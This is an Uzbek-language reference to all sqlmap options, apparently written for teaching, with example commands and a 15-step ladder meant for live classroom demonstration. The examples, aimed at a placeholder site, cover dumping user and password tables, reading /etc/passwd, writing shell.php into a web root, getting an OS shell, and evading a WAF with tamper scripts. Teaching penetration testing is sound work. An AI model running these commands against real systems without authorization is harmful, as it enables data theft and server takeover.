# SQLMap — BARCHA OPTION'LARNING TO'LIQ SPRAVOCHNIGI (o'zbekcha)

> Manba: `sqlmap -hh` (joriy versiya 1.10.12, rasmiy GitHub repodan olingan, 2026-yil holatiga ko'ra). Har bir variant/kalit uchun: **nima qiladi** (tarif) + **misol**. Oxirida — **eng oddiydan eng murakkabgacha** kombinatsiyalar zinapoyasi (15 bosqich).
>
> Eslatma: ba'zi kam ishlatiladigan variantlar (`--odata`, `--hql`, `--sparql` kabi) yangi versiyalarda qo'shilgan — eski o'quv materiallarida yo'q bo'lishi mumkin.

---

## 1. TARGET (Nishon) — qaysi saytni/so'rovni tekshiramiz

Bulardan **kamida bittasi** majburiy — SQLMap qayerga so'rov yuborishini bilishi kerak.

| Kalit | Tarif |
|---|---|
| `-u URL`, `--url=URL` | Nishon URL manzili (masalan `"http://site.com/vuln.php?id=1"`) — **eng ko'p ishlatiladigan, boshlang'ich variant**. |
| `-d DIRECT` | Ma'lumotlar bazasiga HTTP orqali emas, **to'g'ridan-to'g'ri ulanish** satri (masalan, agar bizda DB login-paroli bo'lsa). |
| `-l LOGFILE` | Nishonlarni Burp, WebScarab yoki HAR log faylidan o'qib olish. |
| `-m BULKFILE` | Bir nechta nishonni matn faylidan o'qib, hammasini ketma-ket skanerlash. |
| `-r REQUESTFILE` | HTTP so'rovini faylidan yuklash (Burp'dan saqlangan to'liq so'rov). |
| `-g DORK`, `--dork=` | Google dork natijalarini nishon URL sifatida ishlatish. |
| `-c CONFIGFILE` | Variantlarni INI konfiguratsiya faylidan yuklash. |
| `--openapi=` | OpenAPI/Swagger fayl yoki URL'dan nishonlarni avtomatik chiqarib olish. |
| `--openapi-base=` | Host'i yo'q OpenAPI/Swagger spetsifikatsiyasi uchun bazaviy URL. |
| `--openapi-tags=` | Faqat ma'lum teglarga ega operatsiyalardan nishon olish. |

**Eng oddiy misol:**
```bash
sqlmap -u "http://site.com/vuln.php?id=1"
```

---

## 2. REQUEST (So'rov) — HTTP so'rovini qanday tuzish

| Kalit | Tarif |
|---|---|
| `-A AGENT`, `--user-agent=` | HTTP User-Agent header qiymati. |
| `-H HEADER`, `--header=` | Qo'shimcha header (masalan `"X-Forwarded-For: 127.0.0.1"`). |
| `-X METHOD`, `--method=` | Majburiy HTTP metodini belgilash (masalan `PUT`). |
| `--data=DATA` | POST orqali yuboriladigan ma'lumot satri (masalan `"id=1"`). |
| `--param-del=` | Parametr qiymatlarini ajratish uchun belgi (masalan `&`). |
| `--cookie=` | HTTP Cookie header qiymati (masalan `"PHPSESSID=a8d127e.."`). |
| `--cookie-del=` | Cookie qiymatlarini ajratish uchun belgi (masalan `;`). |
| `--live-cookies=` | Doim yangilanib turuvchi cookie faylini yuklash (sessiya tez eskiradigan saytlar uchun). |
| `--load-cookies=` | Netscape/wget formatidagi cookie faylini yuklash. |
| `--drop-set-cookie` | Javobdagi Set-Cookie headerini e'tiborsiz qoldirish. |
| `--browser` | Anti-bot (Cloudflare kabi) tekshiruvlarni o'tish uchun headless brauzerdan foydalanish. |
| `--http1.0` | HTTP 1.0 versiyasidan foydalanish (eski). |
| `--http2` | HTTP/2 versiyasidan foydalanish (eksperimental). |
| `--mobile` | User-Agent orqali smartfonni taqlid qilish. |
| `--random-agent` | Tasodifiy, haqiqiy brauzer User-Agent qiymatini ishlatish (**WAF/filtr aylanib o'tishda juda foydali**). |
| `--host=` | HTTP Host header qiymati. |
| `--referer=` | HTTP Referer header qiymati. |
| `--headers=` | Bir nechta qo'shimcha header (masalan `"Accept-Language: fr\nETag: 123"`). |
| `--auth-type=` | HTTP autentifikatsiya turi (Basic, Digest, Bearer...). |
| `--auth-cred=` | HTTP autentifikatsiya hisob ma'lumotlari (`login:parol`). |
| `--auth-file=` | HTTP autentifikatsiya uchun PEM sertifikat/kalit fayli. |
| `--auth-refresh=` | HTTP 401 kelganda autentifikatsiyani yangilash uchun skript ishga tushirish. |
| `--abort-code=` | Muayyan HTTP xato kodi(lari) kelsa to'xtash (masalan `401`). |
| `--ignore-code=` | Muayyan HTTP xato kodi(lari)ni e'tiborsiz qoldirish. |
| `--ignore-proxy` | Tizimning standart proxy sozlamalarini e'tiborsiz qoldirish. |
| `--ignore-redirects` | Yo'naltirish (redirect) urinishlarini e'tiborsiz qoldirish. |
| `--ignore-timeouts` | Ulanish vaqti tugashi (timeout)ni e'tiborsiz qoldirish. |
| `--proxy=` | Nishonga ulanish uchun proxy ishlatish. |
| `--proxy-cred=` | Proxy autentifikatsiya hisob ma'lumotlari. |
| `--proxy-file=` | Proxylar ro'yxatini fayldan yuklash. |
| `--proxy-freq=` | Ro'yxatdagi proxy'ni necha so'rovdan keyin almashtirish. |
| `--tor` | Tor anonimlik tarmog'idan foydalanish. |
| `--tor-port=` | Standart bo'lmagan Tor proxy portini belgilash. |
| `--tor-type=` | Tor proxy turi (HTTP, SOCKS4 yoki SOCKS5 — standart). |
| `--check-tor` | Tor to'g'ri ishlatilayotganini tekshirish. |
| `--delay=` | Har bir HTTP so'rov orasidagi kechikish (soniyada) — **rate-limit'dan qochish uchun**. |
| `--timeout=` | Ulanish vaqti tugashidan oldin kutish (standart 30 soniya). |
| `--retries=` | Ulanish vaqti tugaganda qayta urinishlar soni (standart 3). |
| `--retry-on=` | Javob mazmuni regexga mos kelsa so'rovni qayta urinish (masalan `"drop"`). |
| `--randomize=` | Berilgan parametr(lar) qiymatini har so'rovda tasodifiy o'zgartirish (anti-CSRF/unique-value aylanib o'tish). |
| `--safe-url=` | Test davomida muntazam tashrif buyuriladigan "xavfsiz" URL (nishon sezmasligi uchun). |
| `--safe-post=` | Xavfsiz URL'ga yuboriladigan POST ma'lumoti. |
| `--safe-req=` | Xavfsiz HTTP so'rovini fayldan yuklash. |
| `--safe-freq=` | Xavfsiz URL'ga necha oddiy so'rovdan keyin tashrif buyurish. |
| `--skip-urlencode` | Payload ma'lumotlarini URL-kodlashni o'tkazib yuborish. |
| `--skip-xmlencode` | SOAP/XML uchun xavfsiz kodlashni o'tkazib yuborish. |
| `--csrf-token=` | Anti-CSRF tokenni saqlovchi parametr nomi. |
| `--csrf-url=` | Anti-CSRF tokenni olish uchun tashrif buyuriladigan URL. |
| `--csrf-method=` | Anti-CSRF token sahifasiga tashrif uchun HTTP metodi. |
| `--csrf-data=` | Anti-CSRF token sahifasiga tashrif chog'ida yuboriladigan POST ma'lumoti. |
| `--csrf-retries=` | Anti-CSRF token olish uchun qayta urinishlar soni. |
| `--force-ssl` | SSL/HTTPS ishlatishni majburlash. |
| `--chunked` | HTTP chunked uzatish kodlangan (POST) so'rovlardan foydalanish (**WAF bypass**). |
| `--hpp` | HTTP parameter pollution usulidan foydalanish (**WAF bypass**). |
| `--eval=` | So'rov yuborilishidan oldin Python kodini bajarish (masalan hisoblangan parametr uchun: `"import hashlib;id2=hashlib.md5(id.encode()).hexdigest()"`). |

**Misollar:**
```bash
sqlmap -u "http://site.com/?id=1" --cookie="PHPSESSID=abc123"
sqlmap -u "http://site.com/" --data="uid=1&name=test"
sqlmap -r request.txt --random-agent
sqlmap -u "http://site.com/?id=1" --proxy="http://127.0.0.1:8080"   # Burp orqali o'tkazish
```

---

## 3. OPTIMIZATION (Tezlashtirish)

| Kalit | Tarif |
|---|---|
| `-o` | Barcha optimizatsiya kalitlarini yoqish. |
| `--no-keep-alive` | Doimiy (Keep-Alive) HTTP(s) ulanishlarni o'chirish. |
| `--null-connection` | Sahifa uzunligini haqiqiy HTTP javob tanasisiz olish (tezroq, trafikni tejaydi). |
| `--threads=` | Bir vaqtda ishlaydigan maksimal HTTP(s) so'rovlar soni (standart 1) — **ko'paytirish tezlikni oshiradi**. |

**Misol:**
```bash
sqlmap -u "http://site.com/?id=1" --threads=10 --batch
```

---

## 4. INJECTION (In'ektsiya) — qaysi parametr, qanday payload

| Kalit | Tarif |
|---|---|
| `-p TESTPARAMETER` | Tekshiriladigan aniq parametr(lar)ni belgilash (masalan `-p id`). |
| `--skip=` | Berilgan parametr(lar)ni tekshirishdan o'tkazib yuborish. |
| `--skip-static` | Dinamik ko'rinmaydigan parametrlarni tekshirmaslik. |
| `--param-exclude=` | Parametrlarni testdan chiqarib tashlash uchun regexp (masalan `"sess"`). |
| `--param-filter=` | Joyiga qarab tekshiriladigan parametrlarni tanlash (masalan `"POST"`). |
| `--dbms=` | Orqa-tomondagi DBMS'ni majburan belgilash (masalan `--dbms=MySQL`) — **aniqlashni tezlashtiradi**. |
| `--dbms-cred=` | DBMS autentifikatsiya hisob ma'lumotlari. |
| `--esperanto` | DBMS'ga bog'liq bo'lmagan universal enumeration dvigatelidan foydalanish. |
| `--os=` | Orqa-tomondagi DBMS operatsion tizimini majburan belgilash. |
| `--invalid-bignum` | Qiymatlarni bekor qilish uchun katta sonlardan foydalanish. |
| `--invalid-logical` | Qiymatlarni bekor qilish uchun mantiqiy amallardan foydalanish. |
| `--invalid-string` | Qiymatlarni bekor qilish uchun tasodifiy satrlardan foydalanish. |
| `--no-cast` | Payload casting mexanizmini o'chirish. |
| `--no-escape` | Satrni escape qilish mexanizmini o'chirish. |
| `--prefix=` | In'ektsiya payloadi uchun prefiks satri. |
| `--suffix=` | In'ektsiya payloadi uchun suffiks satri. |
| `--tamper=` | In'ektsiya ma'lumotini o'zgartirish uchun tamper skript(lar)idan foydalanish (**WAF bypass**). |
| `--proof` | Topilgan in'ektsiya nuqta(lari)ning eksplutatsiyasini isbotlash. |

**Misollar:**
```bash
sqlmap -u "http://site.com/?id=1&cat=2" -p id              # faqat 'id' ni tekshirish
sqlmap -u "http://site.com/?id=1" --dbms=MySQL --batch     # DBMS aniq bo'lsa, tezroq
sqlmap -u "http://site.com/?id=1" --tamper=space2comment,between
```

---

## 5. DETECTION (Aniqlash) — TRUE/FALSE qanday ajratiladi

| Kalit | Tarif |
|---|---|
| `--level=` | Test darajasi (1-5, standart 1) — yuqoriroq daraja ko'proq payload/chegara sinaydi. |
| `--risk=` | Test riski (1-3, standart 1) — yuqoriroq risk xavfliroq (`OR`, `DROP` kabi) payloadlarni ham sinaydi. |
| `--string=` | So'rov TRUE bo'lganda javobda mos keladigan satr. |
| `--not-string=` | So'rov FALSE bo'lganda javobda mos keladigan satr. |
| `--regexp=` | So'rov TRUE bo'lganda mos keladigan regexp. |
| `--code=` | So'rov TRUE bo'lganda mos keladigan HTTP kodi. |
| `--lengths` | Sahifalarni faqat ularning mazmun uzunligiga qarab solishtirish. |
| `--smart` | Faqat musbat evristik topilsa chuqur (to'liq) testlar o'tkazish — **tezlashtiradi**. |
| `--text-only` | Sahifalarni faqat matnli mazmuniga qarab solishtirish (HTML teglarsiz). |
| `--titles` | Sahifalarni faqat sarlavhalariga (`<title>`) qarab solishtirish. |

**Misollar:**
```bash
sqlmap -u "http://site.com/?id=1" --string="Welcome"       # TRUE belgisi aniq bo'lsa
sqlmap -u "http://site.com/?id=1" --level=5 --risk=3        # eng chuqur, eng xavfli tekshiruv
sqlmap -u "http://site.com/?id=1" --code=200                # TRUE = HTTP 200, FALSE = boshqa
```

---

## 6. TECHNIQUES (Texnikalar) — qaysi SQLi turi ishlatiladi

| Kalit | Tarif |
|---|---|
| `--technique=` | Ishlatiladigan SQLi texnikalari (standart `"BEUSTQ"` — Boolean/Error/Union/Stacked/Time/Query). |
| `--time-sec=` | DBMS javobini kechiktirish soniyasi (standart 5) — time-based uchun. |
| `--disable-stats` | Kechikishni aniqlash uchun statistik modelni o'chirish. |
| `--timeless` | HTTP/2 "timeless" vaqt o'lchashidan foydalanish (tezroq, kechikishsiz). |
| `--multi-bit` | Bir so'rovda bir nechta bitni o'qish uchun render qilingan qatorlardan foydalanish. |
| `--union-cols=` | UNION SQLi uchun tekshiriladigan ustunlar diapazoni (masalan `--union-cols=1-10`). |
| `--union-char=` | Ustunlar sonini brute-force qilish uchun ishlatiladigan belgi. |
| `--union-from=` | UNION so'rovining `FROM` qismida ishlatiladigan jadval (Oracle uchun kerak bo'ladi). |
| `--union-values=` | UNION SQLi uchun ishlatiladigan ustun qiymatlari. |
| `--dns-domain=` | DNS orqali ma'lumot chiqarish (out-of-band) uchun domen nomi (yoki `"interactsh"`). |
| `--second-url=` | Ikkinchi tartibli (second-order) SQLi javobi qidiriladigan sahifa URL'i. |
| `--second-req=` | Ikkinchi tartibli HTTP so'rovini fayldan yuklash. |

**Misollar:**
```bash
sqlmap -u "http://site.com/?id=1" --technique=BEU           # faqat boolean/error/union
sqlmap -u "http://site.com/?id=1" --technique=T --time-sec=10  # faqat time-based, sekin tarmoq uchun
sqlmap -u "http://site.com/?id=1" --union-cols=1-20 --union-char="NULL"
```

---

## 7. FINGERPRINT (Barmoq izi)

| Kalit | Tarif |
|---|---|
| `-f`, `--fingerprint` | DBMS versiyasini keng ko'lamli (extensive) aniqlash. |

**Misol:**
```bash
sqlmap -u "http://site.com/?id=1" -f
```

---

## 8. ENUMERATION (Sanash) — ma'lumotni olish

| Kalit | Tarif |
|---|---|
| `-a`, `--all` | **Hammasini** olish (bitta kalit bilan to'liq avtomatik sanash). |
| `-b`, `--banner` | DBMS bannerini (versiyasini) olish. |
| `--current-user` | Joriy DBMS foydalanuvchisini olish. |
| `--current-db` | Joriy DBMS ma'lumotlar bazasini olish. |
| `--hostname` | DBMS server hostname'ini olish. |
| `--audit` | DBMS xavfsizlik konfiguratsiyasi va imkoniyatlarini audit qilish. |
| `--is-dba` | Joriy foydalanuvchi DBA (administrator) ekanligini tekshirish. |
| `--users` | DBMS foydalanuvchilarini sanash. |
| `--passwords` | DBMS foydalanuvchilarining parol xeshlarini sanash. |
| `--privileges` | DBMS foydalanuvchilarining huquqlarini sanash. |
| `--roles` | DBMS foydalanuvchilarining rollarini sanash. |
| `--links` | DBMS havolalarini (linked servers) sanash. |
| `--dbs` | DBMS ma'lumotlar bazalarini sanash. |
| `--tables` | DBMS ma'lumotlar bazasi jadvallarini sanash. |
| `--columns` | DBMS jadval ustunlarini sanash. |
| `--schema` | DBMS sxemasini (barcha jadval tuzilishini) sanash. |
| `--count` | Jadval(lar) uchun yozuvlar sonini olish. |
| `--dump` | DBMS jadval yozuvlarini "dump" qilish (ko'chirib olish). |
| `--dump-all` | Barcha DBMS jadvallarining barcha yozuvlarini dump qilish. |
| `--search` | Ustun(lar), jadval(lar) va/yoki baza nom(lar)ini qidirish. |
| `--comments` | Sanash paytida DBMS izohlarini (comments) tekshirish. |
| `--statements` | DBMS'da ishlayotgan SQL ifodalarini olish. |
| `--procs` | Saqlangan protsedura/funksiyalar va ularning manba kodini olish. |
| `-D DB` | Sanaladigan DBMS ma'lumotlar bazasi nomi. |
| `-T TBL` | Sanaladigan DBMS jadval(lar)i nomi. |
| `-C COL` | Sanaladigan DBMS ustun(lar)i nomi. |
| `--exclude=` | Sanashdan chiqarib tashlanadigan DBMS identifikator(lar)i. |
| `-U USER` | Sanaladigan DBMS foydalanuvchisi. |
| `--exclude-sysdbs` | Jadvallarni sanashda DBMS tizim ma'lumotlar bazalarini chiqarib tashlash. |
| `--pivot-column=` | Pivot ustun nomi. |
| `--where=` | Jadvalni dump qilishda WHERE shartidan foydalanish. |
| `--start=` | Dump qilinadigan birinchi yozuv. |
| `--stop=` | Dump qilinadigan oxirgi yozuv. |
| `--first=` | Olinadigan birinchi so'rov chiqishi so'z belgisi. |
| `--last=` | Olinadigan oxirgi so'rov chiqishi so'z belgisi. |
| `--sql-query=` | Bajariladigan SQL ifodasi (qo'lda so'rov yuborish). |
| `--sql-shell` | Interaktiv SQL shell so'rash. |
| `--sql-file=` | Berilgan fayl(lar)dan SQL ifodalarini bajarish. |

**Misollar (eng oddiydan murakkabga):**
```bash
sqlmap -u "http://site.com/?id=1" --current-user
sqlmap -u "http://site.com/?id=1" --dbs
sqlmap -u "http://site.com/?id=1" --tables -D testdb
sqlmap -u "http://site.com/?id=1" --dump -T users -D testdb -C name,surname --start=1 --stop=5
sqlmap -u "http://site.com/?id=1" --dump -T users -D testdb --where="role='admin'"
sqlmap -u "http://site.com/?id=1" --sql-shell     # to'g'ridan-to'g'ri interaktiv SQL konsol
```

---

## 9. BRUTE FORCE — mavjud nomlarni taxmin qilish

| Kalit | Tarif |
|---|---|
| `--common-tables` | Keng tarqalgan jadval nomlarining mavjudligini tekshirish (jadval ro'yxatini olish mumkin bo'lmaganda). |
| `--common-columns` | Keng tarqalgan ustun nomlarining mavjudligini tekshirish. |
| `--common-files` | Keng tarqalgan fayllarning mavjudligini tekshirish. |

**Misol:**
```bash
sqlmap -u "http://site.com/?id=1" --common-tables -D testdb
```

---

## 10. USER-DEFINED FUNCTION INJECTION (UDF)

| Kalit | Tarif |
|---|---|
| `--udf-inject` | Maxsus foydalanuvchi-belgilangan funksiyalarni (UDF) in'ektsiya qilish. |
| `--shared-lib=` | Umumiy kutubxonaning (shared library) lokal yo'li. |

**Misol:**
```bash
sqlmap -u "http://site.com/?id=1" --udf-inject --shared-lib=/path/to/lib.so
```

---

## 11. FILE SYSTEM ACCESS (Fayl tizimiga kirish)

| Kalit | Tarif |
|---|---|
| `--file-read=` | Orqa-tomondagi DBMS fayl tizimidan faylni o'qish. |
| `--file-write=` | Lokal faylni orqa-tomondagi DBMS fayl tizimiga yozish. |
| `--file-dest=` | Orqa-tomondagi DBMS'da yoziladigan absolyut fayl yo'li. |

**Misollar:**
```bash
sqlmap -u "http://site.com/?id=1" --file-read="/etc/passwd"
sqlmap -u "http://site.com/?id=1" --file-write="shell.php" --file-dest="/var/www/html/shell.php"
```

---

## 12. OPERATING SYSTEM ACCESS (OS'ga kirish)

| Kalit | Tarif |
|---|---|
| `--os-cmd=` | Operatsion tizim komandasini bajarish (bitta komanda). |
| `--os-shell` | Interaktiv operatsion tizim shell so'rash (**to'liq OS shell**). |
| `--os-pwn` | Out-of-band shell, Meterpreter yoki VNC so'rash. |
| `--os-smbrelay` | Bir-bosishda OOB shell/Meterpreter/VNC (SMB relay orqali). |
| `--os-bof` | Saqlangan protsedura buffer overflow eksplutatsiyasi. |
| `--priv-esc` | Ma'lumotlar bazasi jarayoni foydalanuvchisi huquqini oshirish (privilege escalation). |
| `--msf-path=` | Metasploit Framework o'rnatilgan lokal yo'l. |
| `--tmp-path=` | Masofaviy vaqtinchalik fayllar papkasining absolyut yo'li. |

**Misollar:**
```bash
sqlmap -u "http://site.com/?id=1" --os-cmd="whoami"
sqlmap -u "http://site.com/?id=1" --os-shell
sqlmap -u "http://site.com/?id=1" --os-shell --technique=E   # natija kelmasa, error-based bilan sinash
```

---

## 13. WINDOWS REGISTRY ACCESS

| Kalit | Tarif |
|---|---|
| `--reg-read` | Windows registry kalitining qiymatini o'qish. |
| `--reg-add` | Windows registry kalitiga qiymat yozish. |
| `--reg-del` | Windows registry kalitining qiymatini o'chirish. |
| `--reg-key=` | Windows registry kaliti (yo'li). |
| `--reg-value=` | Windows registry kalit qiymati nomi. |
| `--reg-data=` | Windows registry kalit qiymatining ma'lumoti. |
| `--reg-type=` | Windows registry kalit qiymati turi. |

**Misol:**
```bash
sqlmap -u "http://site.com/?id=1" --reg-read --reg-key="HKEY_LOCAL_MACHINE\SOFTWARE" --reg-value="ProductName"
```

---

## 14. GENERAL (Umumiy sozlamalar)

| Kalit | Tarif |
|---|---|
| `-s SESSIONFILE` | Saqlangan (.sqlite) fayldan sessiyani yuklash. |
| `-t TRAFFICFILE` | Barcha HTTP trafikni matn fayliga yozish (**debug uchun juda foydali**). |
| `--abort-on-empty` | Natija bo'sh bo'lsa, ma'lumot olishni to'xtatish. |
| `--answers=` | Oldindan belgilangan javoblarni o'rnatish (masalan `"quit=N,follow=N"`). |
| `--base64=` | Base64 kodlangan ma'lumotni o'z ichiga olgan parametr(lar). |
| `--base64-safe` | URL va fayl nomi uchun xavfsiz Base64 alifbosidan foydalanish. |
| `--batch` | Hech qachon foydalanuvchi kiritishini so'ramaslik, standart xatti-harakatdan foydalanish — **avtomatlashtirish uchun eng muhim kalit**. |
| `--binary-fields=` | Binary qiymatli natija maydonlari (masalan `"digest"`). |
| `--check-internet` | Nishonni baholashdan oldin internet ulanishini tekshirish. |
| `--cleanup` | DBMS'ni sqlmap'ga xos UDF va jadvallardan tozalash. |
| `--crawl=` | Nishon URL'dan boshlab saytni "o'rmalash" (crawl) — barcha havolalarni avtomatik topish. |
| `--crawl-exclude=` | Crawl qilishdan chiqarib tashlanadigan sahifalar uchun regexp (masalan `"logout"`). |
| `--csv-del=` | CSV chiqishida ajratuvchi belgi (standart `","`). |
| `--charset=` | Ko'r SQLi uchun belgilar to'plami (masalan `"0123456789abcdef"` — brute-force'ni tezlashtiradi). |
| `--dump-file=` | Dump qilingan ma'lumotni maxsus faylga saqlash. |
| `--dump-format=` | Dump ma'lumot formati (CSV — standart, HTML, SQLITE, JSONL). |
| `--encoding=` | Ma'lumot olish uchun ishlatiladigan belgilar kodlashi (masalan `GBK`). |
| `--eta` | Har bir chiqish uchun taxminiy yetib kelish vaqtini (ETA) ko'rsatish. |
| `--flush-session` | Joriy nishon uchun sessiya fayllarini tozalash (**qayta boshlash kerak bo'lsa foydali**). |
| `--forms` | Nishon URL'dagi formalarni tahlil qilish va tekshirish. |
| `--fresh-queries` | Sessiya faylida saqlangan so'rov natijalarini e'tiborsiz qoldirish. |
| `--gpage=` | Belgilangan sahifa raqamidan dork natijalaridan foydalanish. |
| `--har=` | Barcha HTTP trafikni HAR fayliga yozish. |
| `--hex` | Ma'lumot olishda hex konvertatsiyadan foydalanish (ba'zi nostandart belgilar bilan ishlashda foydali). |
| `--mine-params` | Yashirin (bog'lanmagan) GET parametrlarni qidirib topish. |
| `--output-dir=` | Maxsus chiqish papkasi yo'li. |
| `--parse-errors` | Javoblardan DBMS xato xabarlarini tahlil qilib ko'rsatish (**debug uchun birinchi qadam**). |
| `--preprocess=` | So'rovni oldindan qayta ishlash uchun skript(lar)dan foydalanish. |
| `--postprocess=` | Javobni keyin qayta ishlash uchun skript(lar)dan foydalanish. |
| `--repair` | Noma'lum belgi markeri (`?`) bo'lgan yozuvlarni qayta dump qilish. |
| `--report-json=` | Bajarilish natijalarini JSON fayliga saqlash. |
| `--save=` | Variantlarni INI konfiguratsiya fayliga saqlash. |
| `--scope=` | Nishonlarni filtrlash uchun regexp (ko'p nishonli rejimda). |
| `--skip-heuristics` | Zaifliklarni evristik aniqlashni o'tkazib yuborish. |
| `--skip-waf` | WAF/IPS himoyasini evristik aniqlashni o'tkazib yuborish (**shovqinni kamaytiradi**). |
| `--table-prefix=` | Vaqtinchalik jadvallar uchun prefiks (standart `"sqlmap"`). |
| `--test-filter=` | Payload va/yoki sarlavhalar bo'yicha testlarni tanlash (masalan `ROW`). |
| `--test-skip=` | Payload va/yoki sarlavhalar bo'yicha testlarni o'tkazib yuborish (masalan `BENCHMARK`). |
| `--time-limit=` | Vaqt chegarasi bilan ishlash (soniyada, masalan `3600`). |
| `--unsafe-naming` | DBMS identifikatorlarini escape qilishni o'chirish (masalan `"user"`). |
| `--web-root=` | Veb-server hujjat ildizi papkasi (masalan `"/var/www"`). |

**Misollar:**
```bash
sqlmap -u "http://site.com/?id=1" --batch                      # hech narsa so'ramaydi, avtomatik davom etadi
sqlmap -u "http://site.com/?id=1" --batch -t /tmp/traffic.txt  # butun trafikni log qilish (debug)
sqlmap -u "http://site.com/" --crawl=3 --batch                 # saytni 3 daraja chuqurlikda o'rmalab, hammasini tekshirish
sqlmap -u "http://site.com/?id=1" --flush-session --batch      # eski sessiyani tashlab, qaytadan boshlash
```

---

## 15. NON-SQL INJECTION (SQL bo'lmagan in'ektsiya turlari)

> Bular SQLMap'ning yangi versiyalarida qo'shilgan — endi u faqat SQLi emas, boshqa so'rov tillariga ham hujum qiladi.

| Kalit | Tarif |
|---|---|
| `--graphql` | GraphQL in'ektsiyasini tekshirish. |
| `--hql` | HQL/JPQL (Hibernate ORM) in'ektsiyasini tekshirish. |
| `--jwt` | JSON Web Token (JWT)larni zaiflik uchun audit qilish. |
| `--ldap` | LDAP in'ektsiyasini tekshirish. |
| `--nosql` | NoSQL in'ektsiyasini tekshirish. |
| `--odata` | OData `$filter` in'ektsiyasini tekshirish. |
| `--sparql` | SPARQL in'ektsiyasini tekshirish. |
| `--ssti` | Server-side template injection (SSTI)ni tekshirish. |
| `--xpath` | XPath in'ektsiyasini tekshirish. |
| `--xslt` | XSLT in'ektsiyasini tekshirish. |
| `--xxe` | XML External Entity (XXE) in'ektsiyasini tekshirish. |
| `--oob-server=` | Ko'r `--xxe` uchun out-of-band server. |
| `--oob-token=` | O'z-serveringiz (`--oob-server`) uchun autentifikatsiya tokeni. |

**Misollar:**
```bash
sqlmap -u "http://site.com/graphql" --data='{"query":"{user(id:1){name}}"}' --graphql
sqlmap -u "http://site.com/api" --jwt
```

---

## 16. MISCELLANEOUS (Boshqa, toifasiz)

| Kalit | Tarif |
|---|---|
| `-z MNEMONICS` | Qisqa mnemonika ishlatish (masalan `"flu,bat,ban,tec=EU"` — ko'p variantni bitta qisqa yozuvda berish). |
| `--alert=` | SQL in'ektsiya topilganda host OS komandasi(lari)ni bajarish (masalan ovozli signal yoki xabar yuborish). |
| `--beep` | Savol so'ralganda va/yoki zaiflik topilganda signal (beep) berish. |
| `--dependencies` | Yo'q (ixtiyoriy) sqlmap bog'liqliklarini tekshirish. |
| `--disable-coloring` | Konsol chiqishi rangini o'chirish. |
| `--disable-hashing` | Jadval dump'larida xesh tahlilini o'chirish. |
| `--gui` | Grafik foydalanuvchi interfeysi (veb-brauzerda). |
| `--list-tampers` | Mavjud tamper skriptlari ro'yxatini ko'rsatish. |
| `--no-logging` | Faylga logging'ni o'chirish. |
| `--no-truncate` | Konsol chiqishini qisqartirishni o'chirish (uzun yozuvlar to'liq ko'rinadi). |
| `--offline` | Oflayn rejimda ishlash (faqat sessiya ma'lumotidan foydalanadi, nishonga so'rov yubormaydi). |
| `--purge` | sqlmap ma'lumotlar papkasidan barcha mazmunni xavfsiz o'chirish. |
| `--results-file=` | Ko'p-nishonli rejimda CSV natijalar faylining joylashuvi. |
| `--shell` | Interaktiv sqlmap shell so'rash. |
| `--tmp-dir=` | Vaqtinchalik fayllarni saqlash uchun lokal papka. |
| `--tui` | Matnli foydalanuvchi interfeysi (ncurses). |
| `--unstable` | Beqaror ulanishlar uchun variantlarni moslashtirish. |
| `--update` | SQLMap'ni yangilash. |
| `--wizard` | Yangi boshlovchi foydalanuvchilar uchun oddiy "wizard" interfeysi. |

**Misollar:**
```bash
sqlmap --update                                    # dasturni yangilash
sqlmap -u "http://site.com/?id=1" --list-tampers   # mavjud tamper skriptlarini ko'rish
sqlmap --wizard                                    # yangi boshlovchi uchun savol-javob rejimi
```

---

# KOMBINATSIYALAR ZINAPOYASI — eng oddiydan eng murakkabgacha

Bu 15 bosqich sinfda jonli namoyish qilish uchun mo'ljallangan — har bosqich oldingisiga bitta yangi tushuncha/kalit qo'shadi.

**1-bosqich — eng sodda tekshiruv:**
```bash
sqlmap -u "http://site.com/?id=1"
```

**2-bosqich — savollarga javob berib o'tirmaslik uchun:**
```bash
sqlmap -u "http://site.com/?id=1" --batch
```

**3-bosqich — faqat ma'lum parametrni tekshirish:**
```bash
sqlmap -u "http://site.com/?id=1&cat=2" -p id --batch
```

**4-bosqich — POST so'rovini tekshirish:**
```bash
sqlmap -u "http://site.com/login" --data="username=admin&password=test" --batch
```

**5-bosqich — cookie bilan (login qilingan sessiya):**
```bash
sqlmap -u "http://site.com/profile?id=1" --cookie="PHPSESSID=abc123" --batch
```

**6-bosqich — to'liq HTTP so'rovni Burp'dan fayl orqali berish:**
```bash
sqlmap -r request.txt --batch
```

**7-bosqich — asosiy ma'lumotlarni olish:**
```bash
sqlmap -u "http://site.com/?id=1" --batch --banner --current-user --current-db --is-dba
```

**8-bosqich — jadvallarni va ularning mazmunini olish:**
```bash
sqlmap -u "http://site.com/?id=1" --batch --tables -D testdb
sqlmap -u "http://site.com/?id=1" --batch --dump -T users -D testdb
```

**9-bosqich — faqat kerakli ustunlar, faqat ma'lum qatorlar:**
```bash
sqlmap -u "http://site.com/?id=1" --batch --dump -T users -D testdb -C username,password --start=1 --stop=10
```

**10-bosqich — WAF/filtr bor, aniqlash qiyin — himoyani aylanib o'tish:**
```bash
sqlmap -u "http://site.com/?id=1" --batch --random-agent --tamper=space2comment,between --level=3 --risk=2
```

**11-bosqich — faqat bitta SQLi texnikasiga majburlash (boshqalari muammo tug'dirsa):**
```bash
sqlmap -u "http://site.com/?id=1" --batch --technique=E --tamper=space2comment
```

**12-bosqich — tezlikni oshirish + proxy orqali kuzatish:**
```bash
sqlmap -u "http://site.com/?id=1" --batch --threads=5 --proxy="http://127.0.0.1:8080"
```

**13-bosqich — anti-CSRF tokenli forma bilan ishlash:**
```bash
sqlmap -u "http://site.com/action" --data="id=1&csrf=WfF1szMU..." --csrf-token="csrf" --batch
```

**14-bosqich — fayl o'qish (DBA huquqi bor deb faraz qilib):**
```bash
sqlmap -u "http://site.com/?id=1" --batch --is-dba
sqlmap -u "http://site.com/?id=1" --batch --file-read="/etc/passwd"
```

**15-bosqich — to'liq OS shell olish (eng yuqori daraja):**
```bash
sqlmap -u "http://site.com/?id=1" --batch --os-shell --technique=E
```

---

## O'qituvchi uchun qisqa maslahat

Darsda talabalarga shu zinapoyani **jonli terminalda, bosqichma-bosqich** ko'rsating — har safar bitta kalit qo'shib, natija qanday o'zgarishini solishtiring. Bu ularga "nega bu kalit kerak" degan savolga javobni **ko'z bilan** ko'rsatadi, faqat yodlab emas.
